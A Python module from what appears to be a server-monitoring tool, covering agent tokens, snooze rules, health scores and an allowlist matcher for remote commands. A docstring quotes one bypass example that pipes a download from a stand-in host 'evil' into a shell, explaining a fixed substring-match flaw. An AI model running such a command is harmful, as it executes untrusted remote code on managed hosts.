import threading
import re
import sqlite3
import json
import time
import secrets
from datetime import datetime, timezone, timedelta
from . import config, pulse
from .state_base import logger, db_lock, _get_conn, shutdown_event, ollama_queue, prefix_range

def get_agent_issues(hostname: str) -> list:
    """Returns active issues for a specific agent."""
    issues = []
    try:
        conn = _get_conn()
        conn.row_factory = sqlite3.Row
        rows = conn.execute(
            "SELECT key, status, channel_type, plugin_name, last_line, last_seen, occurrence_count, severity "
            "FROM problems WHERE key >= ? AND key < ? AND status IN ('active','validating') ORDER BY last_seen DESC",
            prefix_range(f'AGENT|{hostname}|')
        ).fetchall()
        conn.close()
        from . import scope_policy
        issues = [dict(r) for r in rows]
        if scope_policy.root_hidden():
            issues = [i for i in issues if not scope_policy.is_root(i)]
    except Exception as e:
        logger.error(f"DB Error get_agent_issues: {e}")
    return issues

def get_snooze_rules() -> list:
    try:
        conn = _get_conn()
        conn.row_factory = sqlite3.Row
        rows = conn.execute("SELECT * FROM snooze_rules ORDER BY start_hour ASC").fetchall()
        conn.close()
        return [dict(r) for r in rows]
    except Exception as e:
        logger.error(f"DB Error get_snooze_rules: {e}")
        return []

def add_snooze_rule(name: str, channels: str, start_hour: int, end_hour: int, days: str, hosts: str = None) -> bool:
    with db_lock:
        try:
            conn = _get_conn()
            conn.execute(
                "INSERT INTO snooze_rules (name, channels, start_hour, end_hour, days, hosts, enabled, created_at) VALUES (?,?,?,?,?,?,1,datetime('now'))",
                (name, channels, start_hour, end_hour, days, hosts or None)
            )
            conn.commit()
            conn.close()
            return True
        except Exception as e:
            logger.error(f"DB Error add_snooze_rule: {e}")
            return False

def update_snooze_rule(rule_id: int, name: str, channels: str, start_hour: int, end_hour: int, days: str, hosts: str = None) -> bool:
    """False when there is no such rule."""
    with db_lock:
        try:
            conn = _get_conn()
            n = conn.execute("UPDATE snooze_rules SET name=?, channels=?, start_hour=?, end_hour=?, days=?, hosts=? WHERE id=?",
                             (name, channels, start_hour, end_hour, days, hosts, rule_id)).rowcount
            conn.commit()
            conn.close()
            return n > 0
        except Exception as e:
            logger.error(f"DB Error update_snooze_rule: {e}")
            return False


def delete_snooze_rule(rule_id: int) -> bool:
    with db_lock:
        try:
            conn = _get_conn()
            conn.execute("DELETE FROM snooze_rules WHERE id=?", (rule_id,))
            conn.commit()
            conn.close()
            return True
        except Exception as e:
            logger.error(f"DB Error delete_snooze_rule: {e}")
            return False

def toggle_snooze_rule(rule_id: int, enabled: bool) -> bool:
    with db_lock:
        try:
            conn = _get_conn()
            conn.execute("UPDATE snooze_rules SET enabled=? WHERE id=?", (1 if enabled else 0, rule_id))
            conn.commit()
            conn.close()
            return True
        except Exception as e:
            logger.error(f"DB Error toggle_snooze_rule: {e}")
            return False

def apply_snooze_rules():
    """Called every minute; snoozes active issues that fall within an enabled maintenance window."""
    from datetime import datetime as _dt
    now = _dt.now()
    cur_hour = now.hour
    cur_dow  = now.weekday()  # 0=Monday

    rules = get_snooze_rules()
    for rule in rules:
        if not rule.get('enabled'):
            continue
        start_h = rule['start_hour']
        end_h   = rule['end_hour']
        days_str = rule.get('days', '*')

        # Check day-of-week match
        if days_str != '*':
            allowed = {int(d) for d in days_str.split(',') if d.strip().isdigit()}
            if cur_dow not in allowed:
                continue

        # Check hour range (handles wrap-around midnight: start > end)
        if start_h <= end_h:
            in_window = start_h <= cur_hour < end_h
        else:
            in_window = cur_hour >= start_h or cur_hour < end_h

        if not in_window:
            continue

        # Compute snooze_until = today end_hour:00 (or tomorrow if end < start)
        from datetime import timedelta as _td
        snooze_target = now.replace(minute=0, second=0, microsecond=0)
        if start_h > end_h and cur_hour >= start_h:
            snooze_target = (snooze_target + _td(days=1)).replace(hour=end_h)
        else:
            snooze_target = snooze_target.replace(hour=end_h)
        # stored in UTC like every other time: the hours of the rule are local
        snooze_str = snooze_target.astimezone(timezone.utc).isoformat(timespec='seconds')

        # Build channel + host filter
        channels_str = rule.get('channels', '*')
        hosts_str = rule.get('hosts') or '*'
        with db_lock:
            try:
                conn = _get_conn()
                where_conds = ["status IN ('active','validating')", "COALESCE(julianday(snoozed_until), 0) < julianday(?)"]
                where_params = [snooze_str]
                if channels_str != '*':
                    ch_list = [c.strip().lower() for c in channels_str.split(',')]
                    where_conds.append(f"lower(channel_type) IN ({','.join('?'*len(ch_list))})")
                    where_params.extend(ch_list)
                if hosts_str != '*':
                    h_list = [h.strip().lower() for h in hosts_str.split(',')]
                    where_conds.append(f"lower(host) IN ({','.join('?'*len(h_list))})")
                    where_params.extend(h_list)
                conn.execute(
                    f"UPDATE problems SET snoozed_until=? WHERE {' AND '.join(where_conds)}",
                    [snooze_str] + where_params
                )
                conn.commit()
                conn.close()
            except Exception as e:
                logger.error(f"apply_snooze_rules error: {e}")

def get_agent_health() -> list:
    """Returns all agents enriched with alert counts from the problems table."""
    try:
        conn = _get_conn()
        conn.row_factory = sqlite3.Row
        c = conn.cursor()
        c.execute("SELECT hostname, status, last_seen, registered_at, ignore_offline, notes, category, agent_version, agent_group, maintenance_until, last_data_lag_ms, os_name, os_id, privilege, approved, via_proxy FROM agents ORDER BY status ASC, hostname ASC")
        agents = [dict(r) for r in c.fetchall()]
        for ag in agents:
            h = ag['hostname']
            c.execute("""
                SELECT
                    COUNT(*) as total,
                    SUM(CASE WHEN julianday(last_seen) >= julianday('now', '-1 day') THEN 1 ELSE 0 END) as today,
                    SUM(CASE WHEN julianday(last_seen) >= julianday('now', '-7 days') THEN 1 ELSE 0 END) as week,
                    MAX(last_seen) as last_alert
                FROM problems
                WHERE key >= ? AND key < ?
            """, prefix_range(f'AGENT|{h}|'))
            r = c.fetchone()
            ag['alerts_24h']   = r['today'] or 0
            ag['alerts_7d']    = r['week']  or 0
            ag['alerts_total'] = r['total'] or 0
            ag['last_alert']   = r['last_alert']
            _score = 100
            if is_waiting(ag):
                pass
            elif ag.get('status') == 'ONLINE':
                lag_ms = ag.get('last_data_lag_ms') or 0
                lag_penalty = min(int(lag_ms / 6000), 40)
                _score -= lag_penalty
            elif ag.get('maintenance_until'):
                _score -= 20
            else:
                _score -= 40
            alert_penalty = min(ag['alerts_24h'] * 3, 30)
            _score -= alert_penalty
            if is_offline(ag):
                _score -= 10
            ag['health_score'] = max(0, _score)
        conn.close()
        return agents
    except Exception as e:
        logger.error(f"DB Error get_agent_health: {e}")
        return []

def get_alert_timeline(days: int = 7) -> dict:
    """Returns hourly heatmap and daily totals for the last N days."""
    try:
        conn = _get_conn()
        c = conn.cursor()
        c.execute("""
            SELECT strftime('%Y-%m-%d', last_seen) as day,
                   CAST(strftime('%H', last_seen) AS INTEGER) as hour,
                   COUNT(*) as cnt
            FROM problems
            WHERE julianday(last_seen) >= julianday('now', ?)
            GROUP BY day, hour
            ORDER BY day, hour
        """, (f'-{days} days',))
        heatmap = [{"day": r[0], "hour": r[1], "count": r[2]} for r in c.fetchall()]
        c.execute("""
            SELECT strftime('%Y-%m-%d', last_seen) as day, COUNT(*) as cnt,
                   channel_type
            FROM problems
            WHERE julianday(last_seen) >= julianday('now', ?)
            GROUP BY day, channel_type
            ORDER BY day
        """, (f'-{days} days',))
        by_channel = [{"day": r[0], "count": r[1], "channel": r[2] or 'OTHER'} for r in c.fetchall()]
        conn.close()
        return {"heatmap": heatmap, "by_channel": by_channel, "days": days}
    except Exception as e:
        logger.error(f"DB Error get_alert_timeline: {e}")
        return {"heatmap": [], "by_channel": [], "days": days}

def get_plugin_stats(without_root: bool = False) -> list:
    """Returns per-plugin alert counts from active problems + issue_history (30 days)."""
    try:
        conn = _get_conn()
        c = conn.cursor()
        not_root = "AND lower(coalesce(channel_type,'')) != 'root'" if without_root else ""
        # Active issues — uses indexed plugin_name column
        c.execute(f"""
            SELECT
                plugin_name,
                COUNT(*) as active,
                SUM(CASE WHEN last_seen >= date('now') THEN 1 ELSE 0 END) as today,
                MAX(last_seen) as last_seen
            FROM problems
            WHERE plugin_name IS NOT NULL AND plugin_name != ''
              AND lower(plugin_name) != 'unknown' {not_root}
            GROUP BY plugin_name
        """)
        active_rows = {r[0]: {"active": r[1], "today": r[2] or 0, "last_seen": r[3]} for r in c.fetchall()}

        # Historical (last 30 days)
        c.execute(f"""
            SELECT plugin_name, COUNT(*) as resolved_30d, MAX(resolved_at) as last_resolved
            FROM issue_history
            WHERE plugin_name IS NOT NULL AND plugin_name != ''
              AND lower(plugin_name) != 'unknown' {not_root}
              AND julianday(resolved_at) > julianday('now', '-30 days')
            GROUP BY plugin_name
        """)
        hist_rows = {r[0]: {"resolved_30d": r[1], "last_resolved": r[2]} for r in c.fetchall()}
        conn.close()

        all_plugins = set(active_rows) | set(hist_rows)
        result = []
        for p in all_plugins:
            a = active_rows.get(p, {})
            h = hist_rows.get(p, {})
            result.append({
                "plugin": p,
                "total": (a.get("active", 0) + h.get("resolved_30d", 0)),
                "today": a.get("today", 0),
                "active": a.get("active", 0),
                "resolved_30d": h.get("resolved_30d", 0),
                "last_seen": a.get("last_seen") or h.get("last_resolved"),
            })
        return sorted(result, key=lambda x: -x["total"])
    except Exception as e:
        logger.error(f"DB Error get_plugin_stats: {e}")
        return []

def get_issue_user_order(username: str, channel: str) -> list:
    try:
        conn = _get_conn()
        rows = conn.execute(
            "SELECT issue_key FROM issue_user_order WHERE username=? AND channel=? ORDER BY position ASC",
            (username, channel)
        ).fetchall()
        conn.close()
        return [r[0] for r in rows]
    except Exception:
        return []

def set_issue_user_order(username: str, channel: str, keys: list):
    with db_lock:
        try:
            conn = _get_conn()
            conn.execute("DELETE FROM issue_user_order WHERE username=? AND channel=?", (username, channel))
            conn.executemany(
                "INSERT INTO issue_user_order (username, channel, issue_key, position) VALUES (?, ?, ?, ?)",
                [(username, channel, key, pos) for pos, key in enumerate(keys)]
            )
            conn.commit()
            conn.close()
        except Exception as e:
            logger.error(f"set_issue_user_order error: {e}")

def enqueue_message(text, channel="general", msg_type="problem", context=None):
    ollama_queue.put({"text": text, "channel": channel, "type": msg_type, "context": context})

def delete_all_pending_actions():
    with db_lock:
        try:
            conn = _get_conn()
            conn.execute("DELETE FROM actions WHERE status='pending'")
            conn.commit()
            conn.close()
            return True
        except Exception as e:
            logger.error(f"DB Error delete_all_pending_actions: {e}")
            return False

def delete_action(action_id):
    """Removes a proposal. An action that ran (or is running) stays: it is the only record of what was done."""
    with db_lock:
        try:
            conn = _get_conn()
            cur = conn.execute("DELETE FROM actions WHERE id=? AND status NOT IN "
                               "('executing', 'executed', 'simulated', 'failed', 'unknown')", (action_id,))
            conn.commit()
            conn.close()
            return cur.rowcount == 1
        except Exception as e:
            logger.error(f"DB Error delete_action: {e}")
            return False

def approve_action_mode(action_id):
    """Clear dry_run mode so run_ssh_command_real executes for real."""
    with db_lock:
        try:
            conn = _get_conn()
            conn.execute("UPDATE actions SET mode='approved' WHERE id=?", (action_id,))
            conn.commit()
            conn.close()
        except Exception as e:
            logger.error(f"DB Error approve_action_mode: {e}")

def update_action_command(action_id, new_command, updated_by=None):
    from . import safety
    new_command = safety.upgrade_command(new_command)
    risk, reasons = safety.classify(new_command)
    preview, note = safety.simulate(new_command)
    with db_lock:
        try:
            conn = _get_conn()
            cur = conn.execute("UPDATE actions SET command=?, risk_score=?, risk_reasons=?, dry_run_output=?, mode='dry_run' "
                               "WHERE id=? AND status='pending'",
                               (new_command, int(risk), json.dumps(reasons),
                                f"[SIMULATION] {note}" + (f"\n$ {preview}" if preview else ""), action_id))
            conn.commit()
            conn.close()
            if cur.rowcount != 1:
                return False
        except Exception as e:
            logger.error(f"DB Error update_action_command: {e}")
            return False
    from .state_issues import log_action_event  # the import was missing before -> NameError after the write
    log_action_event(action_id, "command_updated", actor=updated_by, risk_score=risk,
                     details={"new_command": new_command})
    return True

def use_update_script():
    """Once after the upgrade to 198: a proposal that waits with an upgrade over apt or dnf gets the script the sudo rules of
    the machines know, and has to be looked at again; who allowed such an upgrade has the script allowed too."""
    from . import safety
    if get_setting("actions.update_script"):
        return
    try:
        with db_lock:
            conn = _get_conn()
            waiting = [i for i, c in conn.execute("SELECT id, command FROM actions WHERE status IN ('pending', 'reviewed')").fetchall()
                       if safety.upgrade_command(c) != c]
            conn.executemany("UPDATE actions SET status='pending' WHERE id=?", [(i,) for i in waiting])
            conn.commit()
            conn.close()
    except Exception as e:
        logger.error(f"use_update_script: {e}")
        return
    for i in waiting:
        update_action_command(i, safety.UPDATE_CMD, updated_by="sentinel")
    rules = [r["pattern"] for r in list_allowed_commands()]
    if safety.UPDATE_CMD not in rules and any(safety.upgrade_command(p) != p for p in rules):
        add_allowed_command(safety.UPDATE_CMD, "Upgrade all packages, no restart", risk_max=30,
                            note="Added by Sentinel 198 next to the rule for apt or dnf")
    set_setting("actions.update_script", "1")

def add_allowed_command(pattern, description="", auto_execute=False, risk_max=30, note=""):
    with db_lock:
        try:
            conn = _get_conn()
            now = datetime.now(timezone.utc).isoformat()
            c = conn.cursor()
            c.execute(
                "INSERT INTO allowed_commands (pattern, description, auto_execute, risk_max, note, created_at) "
                "VALUES (?, ?, ?, ?, ?, ?)",
                (pattern, description, 1 if auto_execute else 0, int(risk_max), note, now)
            )
            rid = c.lastrowid
            conn.commit()
            conn.close()
            return rid
        except Exception as e:
            logger.error(f"DB Error add_allowed_command: {e}")
            return None

def list_allowed_commands():
    try:
        conn = _get_conn()
        conn.row_factory = sqlite3.Row
        c = conn.cursor()
        c.execute("SELECT * FROM allowed_commands ORDER BY id ASC")
        rows = c.fetchall()
        conn.close()
        return [dict(r) for r in rows]
    except Exception as e:
        logger.error(f"DB Error list_allowed_commands: {e}")
        return []

def delete_allowed_command(cmd_id):
    with db_lock:
        try:
            conn = _get_conn()
            conn.execute("DELETE FROM allowed_commands WHERE id=?", (cmd_id,))
            conn.commit()
            conn.close()
            return True
        except Exception as e:
            logger.error(f"DB Error delete_allowed_command: {e}")
            return False

def update_allowed_command(cmd_id, **kwargs):
    allowed_fields = {'pattern', 'description', 'auto_execute', 'risk_max', 'note'}
    updates = {k: v for k, v in kwargs.items() if k in allowed_fields}
    if not updates:
        return False
    if 'auto_execute' in updates:
        updates['auto_execute'] = 1 if updates['auto_execute'] else 0
    if 'risk_max' in updates:
        updates['risk_max'] = int(updates['risk_max'])
    with db_lock:
        try:
            conn = _get_conn()
            set_clause = ', '.join(f"{k}=?" for k in updates)
            values = list(updates.values()) + [cmd_id]
            conn.execute(f"UPDATE allowed_commands SET {set_clause} WHERE id=?", values)
            conn.commit()
            conn.close()
            return True
        except Exception as e:
            logger.error(f"DB Error update_allowed_command: {e}")
            return False

def check_command_allowed(command):
    """Returns first matching allowed_command rule or None.

    SECURITY: the WHOLE command is compared, not a substring. The former fallback
    `rule['pattern'] in command` meant the allowlist could be bypassed by appending
    anything via && / | ('ss -tlnp && curl evil|sh' contains 'ss -tlnp'),
    which made the whole allowlist + safety classifier ineffective.
    Wildcards are limited by command_matches(), so stored rules need no migration.
    """
    cmd = (command or '').strip()
    if not cmd:
        return None
    for rule in list_allowed_commands():
        try:
            if command_matches(cmd, (rule.get('pattern') or '').strip()):
                return rule
        except Exception:
            pass
    return None


# The only characters a wildcard may stand for: none of them means anything to a
# shell in the middle of a line. A list of what is allowed, not of what is not —
# no operator, redirect, quote, escape, expansion, comment, glob or line break.
_WILD_CHAR = r'[\w.,:/@%+=-]'
# No space: a wildcard stays inside one word, and a word it begins cannot be an option ("-H host", "--no-block")
_NOT_AN_OPTION = r'(?!(?<![^ ])-)'
# "systemctl restart a.service b.service" (an automatic fix of several units): passes when each unit passes the same rule
_UNITS = re.compile(r'systemctl (restart|status)((?: [A-Za-z0-9_@][A-Za-z0-9:_.@\\-]*\.service){2,})')
_WILD_TOKEN = re.compile(r'(\*+|\?|\[!?\]?[^\]]*\])')


def _climbs(text: str) -> int:
    """How many parts of the paths in it are '..'."""
    return re.split(r'[\s/=:]', text).count('..')


def command_matches(cmd: str, pattern: str) -> bool:
    """True if the command is the rule as written, or fills its wildcards safely.

    '*', '?' and '[...]' keep their glob meaning, restricted to _WILD_CHAR (no space, so one
    word), never start a word with '-' and never lead to a parent directory ('..'); all other
    text, including '|', '>' or ';' of a compound rule, must be there literally.
    """
    if not pattern:
        return False
    if cmd == pattern:
        return True
    several = _UNITS.fullmatch(cmd)
    if several and all(command_matches(f"systemctl {several[1]} {unit}", pattern) for unit in several[2].split()):
        return True                      # otherwise the rule may still name the units itself
    if _climbs(cmd) > _climbs(pattern):  # "/var/log/*" is not "/var/log/../../etc/shadow"
        return False
    regex = []
    for i, part in enumerate(_WILD_TOKEN.split(pattern)):
        if not i % 2:
            regex.append(re.escape(part))
        elif part[0] == '*':
            regex.append(_NOT_AN_OPTION + _WILD_CHAR + '*')
        elif part == '?':
            regex.append(_NOT_AN_OPTION + _WILD_CHAR)
        else:
            body, negate = part[1:-1], ''
            if body.startswith('!'):
                body, negate = body[1:], '^'
            body = body.replace('\\', '\\\\').replace('[', '\\[').replace('^', '\\^')
            regex.append(f'{_NOT_AN_OPTION}(?={_WILD_CHAR})[{negate}{body}]')
    try:
        return re.fullmatch(''.join(regex), cmd) is not None
    except re.error:
        return False


def agent_token_row(hostname):
    """(token, token_issued) of a registered machine, or None."""
    with db_lock:
        conn = _get_conn()
        try:
            return conn.execute("SELECT token, COALESCE(token_issued, 0) FROM agents WHERE hostname = ?",
                                (hostname,)).fetchone()
        finally:
            conn.close()


def mark_token_issued(hostname):
    """The machine reported with its own token — the shared registration token no longer applies to it."""
    with db_lock:
        conn = _get_conn()
        try:
            conn.execute("UPDATE agents SET token_issued = 1 WHERE hostname = ? AND COALESCE(token_issued, 0) = 0",
                         (hostname,))
            conn.commit()
        finally:
            conn.close()


def register_new_agent(hostname, token, category=None, web_ui_url=None, approved=True):
    now_str = datetime.now(timezone.utc).isoformat()
    if category is None:
        if hostname.startswith('sentinel-alert'):
            category = 'alert'
        elif hostname.startswith('sentinel-hw-'):
            category = 'hw'
    with db_lock:
        conn = None
        try:
            conn = _get_conn()
            conn.execute("""
                INSERT INTO agents (hostname, token, registered_at, last_seen, status, category, notes, approved)
                VALUES (?, ?, ?, ?, ?, ?, ?, ?)
                ON CONFLICT(hostname) DO UPDATE SET token=excluded.token, token_prev=NULL, token_prev_until=NULL,
                    registered_at=COALESCE(registered_at, excluded.registered_at),
                    category=COALESCE(excluded.category, category),
                    notes=COALESCE(excluded.notes, notes)
            """, (hostname, token, now_str, now_str, 'OFFLINE' if approved else 'PENDING', category, web_ui_url, 1 if approved else 0))
            return True
        except Exception as e:
            logger.error(f"DB Error register_new_agent: {e}")
            return False
        finally:
            if conn is not None: conn.close()

def update_agent_ip(hostname: str, ip: str):
    if not ip or ip in ('127.0.0.1', '::1', 'localhost', '0.0.0.0'):
        return
    with db_lock:
        conn = None
        try:
            conn = _get_conn()
            row = conn.execute("SELECT ip_addresses FROM agents WHERE hostname=?", (hostname,)).fetchone()
            if row is None:
                return
            ips = json.loads(row[0] or '[]')
            if ip not in ips:
                ips = [*ips[-19:], ip]
                conn.execute("UPDATE agents SET ip_addresses=? WHERE hostname=?", (json.dumps(ips), hostname))
                conn.commit()
        except Exception as e:
            logger.error(f"update_agent_ip: {e}")
        finally:
            if conn is not None: conn.close()

def get_all_agents():
    try:
        with _get_conn() as conn:
            conn.row_factory = sqlite3.Row
            rows = conn.execute("SELECT * FROM agents ORDER BY hostname ASC").fetchall()
        from . import scope_policy
        return scope_policy.filter_agents([dict(r) for r in rows])
    except Exception as e:
        logger.error(f"DB Error get_all_agents: {e}")
        return []

def set_agent_ignore_offline(hostname, ignore: bool):
    with db_lock:
        conn = None
        try:
            conn = _get_conn()
            conn.execute("UPDATE agents SET ignore_offline = ? WHERE hostname = ?", (1 if ignore else 0, hostname))
            return True
        except Exception as e:
            logger.error(f"DB Error set_agent_ignore_offline: {e}")
            return False
        finally:
            if conn is not None: conn.close()

def token_known(token, previous=False):
    """Is this the current token of any registered machine? Asked before an ingest body is read.
    previous=True also takes the one a rotation has just replaced (within its grace period)."""
    if not token:
        return False
    conn = _get_conn()
    try:
        if conn.execute("SELECT 1 FROM agents WHERE token = ?", (str(token),)).fetchone() is not None:
            return True
        return previous and conn.execute("SELECT 1 FROM agents WHERE token_prev = ? AND token_prev_until > ?",
                                         (str(token), datetime.now(timezone.utc).isoformat())).fetchone() is not None
    finally:
        conn.close()


def verify_agent_token(hostname, token):
    conn = None
    try:
        conn = _get_conn()
        c = conn.execute("SELECT token FROM agents WHERE hostname = ?", (hostname,))
        row = c.fetchone()
        if not (row and row[0] and token):
            return False
        return secrets.compare_digest(str(row[0]).encode("utf-8", "replace"), str(token).encode("utf-8", "replace"))
    except Exception as e:
        logger.error(f"DB Error verify_agent_token: {e}")
        return False
    finally:
        if conn is not None: conn.close()

def agent_token_candidates(hostname):
    """Tokens that currently authenticate this host: the current one and, within its grace period, the previous one."""
    conn = None
    try:
        conn = _get_conn()
        row = conn.execute("SELECT token, token_prev, token_prev_until FROM agents WHERE hostname = ?", (hostname,)).fetchone()
    except Exception as e:
        logger.error(f"DB Error agent_token_candidates: {e}")
        return []
    finally:
        if conn is not None: conn.close()
    if not row or not row[0]:
        return []
    out = [str(row[0])]
    if row[1] and row[2]:
        try:
            if datetime.fromisoformat(row[2]) > datetime.now(timezone.utc):
                out.append(str(row[1]))
        except ValueError:
            pass
    return out


def agent_rotation_info(hostname):
    """(token_issued, token_rotated_at) of the host, or (0, None)."""
    conn = None
    try:
        conn = _get_conn()
        row = conn.execute("SELECT COALESCE(token_issued,0), token_rotated_at FROM agents WHERE hostname = ?", (hostname,)).fetchone()
        return (row[0], row[1]) if row else (0, None)
    except Exception as e:
        logger.error(f"DB Error agent_rotation_info: {e}")
        return (0, None)
    finally:
        if conn is not None: conn.close()


def newest_signed(hostname):
    """Time of the newest accepted signature of the machine (live ones are written with the heartbeat)."""
    conn = _get_conn()
    try:
        row = conn.execute("SELECT COALESCE(newest_signed, 0) FROM agents WHERE hostname = ?", (hostname,)).fetchone()
        return row[0] if row else 0
    finally:
        conn.close()


def relay_nonce_known(hostname, nonce):
    """Was this stored request accepted already?"""
    conn = _get_conn()
    try:
        return conn.execute("SELECT 1 FROM agent_relay_nonces WHERE host = ? AND nonce = ?", (hostname, nonce)).fetchone() is not None
    finally:
        conn.close()


def relay_accepted(hostname, nonce, until, signed_at, criticals=(), proxy=""):
    """A stored request is done: it is not taken again, and nothing older than it changes the present state.
    `criticals`: what of it went only to the history (late_reports.pick)."""
    from . import late_reports
    with db_lock:
        conn = _get_conn()
        try:
            conn.execute("BEGIN IMMEDIATE")
            conn.execute("DELETE FROM agent_relay_nonces WHERE until < ?", (int(datetime.now(timezone.utc).timestamp()),))
            conn.execute("INSERT OR IGNORE INTO agent_relay_nonces (host, nonce, until) VALUES (?,?,?)", (hostname, nonce, until))
            conn.execute("UPDATE agents SET newest_signed = ? WHERE hostname = ? AND COALESCE(newest_signed, 0) < ?",
                         (signed_at, hostname, signed_at))
            if criticals:
                late_reports.store(conn, hostname, criticals, signed_at, proxy, int(datetime.now(timezone.utc).timestamp()))
            conn.commit()
        finally:
            conn.close()


def rotate_agent_token(hostname, new_token, grace_seconds=3600):
    """Makes `new_token` the token of the host; the old one keeps working for `grace_seconds`."""
    now = datetime.now(timezone.utc)
    with db_lock:
        conn = None
        try:
            conn = _get_conn()
            conn.execute("UPDATE agents SET token_prev = token, token_prev_until = ?, token = ?, token_rotated_at = ? WHERE hostname = ?",
                         ((now + timedelta(seconds=grace_seconds)).isoformat(), new_token, now.isoformat(), hostname))
            conn.commit()
            return True
        except Exception as e:
            logger.error(f"DB Error rotate_agent_token: {e}")
            return False
        finally:
            if conn is not None: conn.close()


def set_agent_token(hostname, new_token):
    """Token replaced by a person: the previous one stops working at once (no grace period)."""
    with db_lock:
        conn = None
        try:
            conn = _get_conn()
            conn.execute("UPDATE agents SET token = ?, token_prev = NULL, token_prev_until = NULL WHERE hostname = ?",
                         (new_token, hostname))
            conn.commit()
        finally:
            if conn is not None: conn.close()


def update_agent_heartbeat(hostname, status_str="ONLINE"):
    now_str = datetime.now(timezone.utc).isoformat()
    with db_lock:
        conn = None
        try:
            conn = _get_conn()
            conn.execute("UPDATE agents SET last_seen = ?, status = ?, via_proxy = NULL, offline_waits = NULL WHERE hostname = ?", (now_str, status_str, hostname))
            return True
        except Exception as e:
            logger.error(f"DB Error update_agent_heartbeat: {e}")
            return False
        finally:
            if conn is not None: conn.close()

def report_agent_offline(hostname, last_seen=None, stopped_at=None, stop_reason=None, behind=()):
    """The agent stopped reporting: a finding in the Agents category (high severity).

    Previously only the state switched to OFFLINE — without a finding and without a notification, so
    a stopped agent (or machine) told nobody anything. If the agent announced a stop (SIGTERM)
    before going silent, the finding says so; otherwise it disappeared without a goodbye.
    `behind`: machines that report through this one (a proxy). Their silence is part of this finding.
    """
    from .state_issues import save_problem
    from .finding_text import machines_behind
    was_stopped = bool(stopped_at)
    since_str = (str(last_seen or '')[:16]).replace('T', ' ')
    if was_stopped:
        msg = (f"Agent na {hostname} byl zastaven ({stop_reason or 'SIGTERM'}) a od {since_str} UTC se nehlásí. "
               f"Pokud to nebyl plánovaný zásah, ověřte, kdo službu sentinel-agent zastavil.")
    else:
        msg = (f"Agent na {hostname} se od {since_str} UTC nehlásí — stroj je vypnutý, nedostupný po síti, "
               f"nebo agent skončil bez rozloučení.")
    params = {"host": hostname, "since": since_str, "stopped": was_stopped, "reason": stop_reason or ""}
    if behind:
        params.update(behind=len(behind), names=list(behind[:5]))
        msg += machines_behind(params, "cs")
    return save_problem(f"AGENT|{hostname}|agent_offline", {
        "status": "active",
        "last_line": msg,
        "channel_type": "agent",
        "severity": "high",
        "host": hostname,
        "plugin_name": "agent_offline",
        "last_seen": datetime.now(timezone.utc).isoformat(),
        "details": {"code": "agent_offline", "params": params},
    })


def agent_returned(hostname):
    """The agent reports again. If its outage was reported (there is an offline finding), the finding is
    resolved and the recovery announced, unless the machine was muted in the meantime."""
    from .state_issues import get_problem, mark_resolved
    key = f"AGENT|{hostname}|agent_offline"
    finding = get_problem(key)
    if not finding:
        return False
    mark_resolved(key, reason='agent_back')
    with db_lock:
        conn = _get_conn()
        try:
            row = conn.execute("SELECT ignore_offline, maintenance_until FROM agents WHERE hostname=?",
                               (hostname,)).fetchone()
        finally:
            conn.close()
    now = datetime.now(timezone.utc).isoformat()
    if finding.get('status') == 'snoozed' or (row and (row[0] or str(row[1] or '') > now)):
        return False
    from . import background, notifier
    background.submit("notify", notifier.notify_agent_back, hostname)
    return True


def silent_too_long(now, last_seen, watching_since, timeout_secs):
    """Silence counts only from the moment the server itself was listening: after its restart every
    agent looks old, which would report them all offline and then all back."""
    return (now - max(last_seen, watching_since)).total_seconds() > timeout_secs


def is_agent_approved(hostname):
    """False only for a machine that registered itself and has not been approved yet. An unknown name is not 'pending'."""
    conn = None
    try:
        conn = _get_conn()
        row = conn.execute("SELECT COALESCE(approved,1) FROM agents WHERE hostname = ?", (hostname,)).fetchone()
        return bool(row[0]) if row else True
    except Exception as e:
        logger.error(f"DB Error is_agent_approved: {e}")
        return True
    finally:
        if conn is not None: conn.close()


def agent_category(hostname):
    """Category of a registered machine ('' when none)."""
    with db_lock:
        conn = None
        try:
            conn = _get_conn()
            row = conn.execute("SELECT category FROM agents WHERE hostname = ?", (hostname,)).fetchone()
            return (row[0] or '') if row else ''
        except Exception as e:
            logger.error(f"DB Error agent_category: {e}")
            return ''
        finally:
            if conn is not None: conn.close()


def is_waiting(agent: dict) -> bool:
    """A machine (a row of get_all_agents) that waits for approval: neither online nor offline."""
    return agent.get('approved') in (0, '0', False)


def offline_since(host, plugin, hosts: dict):
    """Since when the machine of a finding has reported nothing, None when it reports (or the finding is about that
    silence). hosts: offline_hosts()."""
    if 'offline' in str(plugin or '').lower():
        return None
    return hosts.get(str(host or '').lower())


def offline_hosts() -> dict:
    return {str(a.get('hostname') or '').lower(): a.get('last_seen') or '' for a in get_all_agents() if is_offline(a)}


def is_offline(agent: dict) -> bool:
    """A machine that should report and does not."""
    return agent.get('status') != 'ONLINE' and not agent.get('ignore_offline') and not is_waiting(agent)


def note_waiting_agent(hostname):
    """A machine that waits for approval has reported. Nothing it sends is kept, only the time."""
    with db_lock:
        conn = None
        try:
            conn = _get_conn()
            conn.execute("UPDATE agents SET last_seen = ?, status = 'PENDING' WHERE hostname = ? AND approved = 0",
                         (datetime.now(timezone.utc).isoformat(), hostname))
        except Exception as e:
            logger.error(f"DB Error note_waiting_agent: {e}")
        finally:
            if conn is not None: conn.close()


def set_agent_approved(hostname, approved=True):
    """An approved machine that has just reported is online at once."""
    recent = (datetime.now(timezone.utc) - timedelta(seconds=int(getattr(config, 'AGENT_HEARTBEAT_TIMEOUT', 180)))).isoformat()
    with db_lock:
        conn = None
        try:
            conn = _get_conn()
            ok = 1 if approved else 0
            cur = conn.execute("UPDATE agents SET approved = ?, status = CASE WHEN ? = 0 THEN 'PENDING' WHEN status != 'PENDING' "
                               "THEN status WHEN last_seen > ? THEN 'ONLINE' ELSE 'OFFLINE' END WHERE hostname = ?",
                               (ok, ok, recent, hostname))
            return cur.rowcount > 0
        except Exception as e:
            logger.error(f"DB Error set_agent_approved: {e}")
            return False
        finally:
            if conn is not None: conn.close()


def pending_agents():
    """Names of the machines waiting for approval, oldest first."""
    try:
        with _get_conn() as conn:
            return [r[0] for r in conn.execute(
                "SELECT hostname FROM agents WHERE COALESCE(approved,1)=0 ORDER BY registered_at, hostname").fetchall()]
    except Exception as e:
        logger.error(f"DB Error pending_agents: {e}")
        return []


def delete_agent(hostname):
    with db_lock:
        conn = None
        try:
            conn = _get_conn()
            conn.execute("DELETE FROM agents WHERE hostname = ?", (hostname,))
            conn.execute("DELETE FROM agent_late_criticals WHERE host = ?", (hostname,))
            return True
        except Exception as e:
